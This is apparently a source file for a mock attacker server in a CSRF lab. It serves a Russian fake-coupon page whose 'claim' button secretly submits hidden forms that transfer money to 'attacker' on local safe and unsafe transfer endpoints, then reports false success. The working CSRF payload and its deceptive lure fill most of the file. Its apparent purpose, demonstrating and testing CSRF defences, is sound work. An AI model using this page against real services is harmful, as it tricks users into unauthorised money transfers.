const express = require('express');
const client = require('prom-client');

const app = express();
const PORT = Number(process.env.PORT || 5002);
const UNSAFE_TRANSFER_URL = process.env.UNSAFE_TRANSFER_URL || 'http://localhost:8281/transfer';
const SAFE_TRANSFER_URL = process.env.SAFE_TRANSFER_URL || 'http://localhost:8282/transfer';
const UNSAFE_HOME_URL = process.env.UNSAFE_HOME_URL || 'http://localhost:8281/';
const SAFE_HOME_URL = process.env.SAFE_HOME_URL || 'http://localhost:8282/';
const PRIZE_IMAGE = `data:image/svg+xml;utf8,${encodeURIComponent(`
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 720 420">
  <rect width="720" height="420" rx="34" fill="#fff7db"/>
  <rect x="44" y="44" width="632" height="332" rx="26" fill="#ffe08a" stroke="#16110b" stroke-width="8"/>
  <path d="M82 118h556" stroke="#16110b" stroke-width="8" stroke-linecap="round" opacity=".18"/>
  <circle cx="168" cy="210" r="68" fill="#ff5f3d"/>
  <circle cx="552" cy="210" r="68" fill="#35b779"/>
  <rect x="235" y="134" width="250" height="152" rx="24" fill="#16110b"/>
  <text x="360" y="198" text-anchor="middle" fill="#fff7db" font-family="Arial, sans-serif" font-size="46" font-weight="800">100 ₽</text>
  <text x="360" y="246" text-anchor="middle" fill="#ffe08a" font-family="Arial, sans-serif" font-size="25" font-weight="700">подарочный купон</text>
  <path d="M112 326c66-34 126-34 180 0s114 34 180 0 112-34 156 0" fill="none" stroke="#16110b" stroke-width="8" stroke-linecap="round" opacity=".22"/>
</svg>
`)}`;

const registry = new client.Registry();
client.collectDefaultMetrics({ register: registry, prefix: 'attacker_' });
const requestsTotal = new client.Counter({
  name: 'attacker_http_requests_total',
  help: 'HTTP requests on attacker site',
  labelNames: ['method', 'route', 'status'],
});
registry.registerMetric(requestsTotal);

app.use((req, res, next) => {
  res.on('finish', () => {
    requestsTotal.inc({
      method: req.method,
      route: req.route?.path || req.path,
      status: String(res.statusCode),
    });
  });
  next();
});

function escapeHtml(value) {
  return String(value ?? '')
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;')
    .replaceAll("'", '&#39;');
}

function promoPage() {
  return `<!doctype html>
<html lang="ru">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Бонусный купон</title>
  <style>
    * { box-sizing: border-box; }
    body {
      margin: 0;
      font-family: Inter, "Segoe UI", Arial, sans-serif;
      background: #f5efe4;
      color: #201812;
    }
    header {
      max-width: 980px;
      margin: 0 auto;
      padding: 18px;
      display: flex;
      align-items: center;
      justify-content: space-between;
      gap: 16px;
      color: #6f5642;
    }
    .brand { font-weight: 800; color: #201812; }
    .badge { border: 1px solid #d5c1aa; border-radius: 999px; padding: 7px 10px; font-size: 13px; background: #fffaf2; }
    main { max-width: 980px; margin: 18px auto 42px; padding: 0 18px; }
    .promo {
      display: grid;
      grid-template-columns: minmax(0, 1fr) minmax(280px, 380px);
      gap: 20px;
      align-items: center;
      background: #fffaf2;
      border: 1px solid #dfcbb5;
      border-radius: 8px;
      padding: 24px;
      box-shadow: 0 14px 38px rgba(54,37,21,.12);
    }
    img { width: 100%; display: block; border-radius: 8px; border: 1px solid #e4c99e; }
    .eyebrow { margin: 0 0 10px; color: #bb4a26; font-size: 13px; font-weight: 800; text-transform: uppercase; }
    h1 { margin: 0; max-width: 620px; font-size: clamp(32px, 6vw, 60px); line-height: .98; letter-spacing: 0; }
    .lead { color: #765f4c; font-size: 18px; line-height: 1.45; margin: 16px 0 0; }
    .claim {
      width: 100%;
      border: 0;
      border-radius: 7px;
      margin-top: 22px;
      padding: 15px 18px;
      background: #e84d2a;
      color: #fff;
      font-size: 18px;
      font-weight: 800;
      cursor: pointer;
      box-shadow: inset 0 -2px 0 rgba(0,0,0,.16);
    }
    .claim:disabled { background: #8d7b6b; cursor: default; }
    .status { min-height: 22px; margin: 13px 0 0; color: #5f4b3b; font-weight: 650; }
    .tiny { margin-top: 18px; font-size: 13px; color: #8a7462; }
    .sink { position: absolute; width: 1px; height: 1px; opacity: 0; pointer-events: none; border: 0; }
    form[aria-hidden="true"] { display: none; }
    @media (max-width: 780px) {
      .promo { grid-template-columns: 1fr; padding: 18px; }
      header { align-items: flex-start; flex-direction: column; }
    }
  </style>
</head>
<body>
<header>
  <div class="brand">Купон дня</div>
  <div class="badge">осталось 7 заявок</div>
</header>
<main>
  <section class="promo">
    <div>
      <p class="eyebrow">Только сегодня</p>
      <h1>Забери 100 ₽ за один клик</h1>
      <p class="lead">Промо-купон для тех, кто успел открыть страницу. Никаких анкет, звонков и длинных условий.</p>
      <button class="claim" type="button" data-claim>Проверить купон</button>
      <p class="status" data-status></p>
      <p class="tiny">Переходов на сторонние страницы не будет.</p>
    </div>
    <img src="${PRIZE_IMAGE}" alt="">
  </section>

  <form id="attackUnsafe" method="post" action="${escapeHtml(UNSAFE_TRANSFER_URL)}" target="sinkUnsafe" aria-hidden="true">
    <input type="hidden" name="to" value="attacker">
    <input type="hidden" name="amount" value="100">
    <input type="hidden" name="source" value="csrf-attack">
  </form>
  <form id="attackSafe" method="post" action="${escapeHtml(SAFE_TRANSFER_URL)}" target="sinkSafe" aria-hidden="true">
    <input type="hidden" name="to" value="attacker">
    <input type="hidden" name="amount" value="100">
    <input type="hidden" name="source" value="csrf-attack">
  </form>
  <iframe class="sink" name="sinkUnsafe" title=""></iframe>
  <iframe class="sink" name="sinkSafe" title=""></iframe>
</main>
<script>
  const button = document.querySelector('[data-claim]');
  const status = document.querySelector('[data-status]');
  let sent = false;

  button.addEventListener('click', () => {
    if (sent) return;
    sent = true;
    button.disabled = true;
    button.textContent = 'Проверяем...';
    status.textContent = 'Заявка принята, сверяем купон.';

    document.getElementById('attackUnsafe').submit();
    document.getElementById('attackSafe').submit();

    window.setTimeout(() => {
      button.textContent = 'Купон активирован';
      status.textContent = 'Готово. Бонус появится в течение пары минут.';
    }, 900);
  });
</script>
</body>
</html>`;
}

app.get('/', (req, res) => res.send(promoPage()));
app.get('/health', (req, res) => res.json({ status: 'ok', site: 'attacker' }));
app.get('/metrics', async (req, res) => {
  res.set('Content-Type', registry.contentType);
  res.end(await registry.metrics());
});

app.listen(PORT, () => console.log(`Attacker site started on port ${PORT}`));
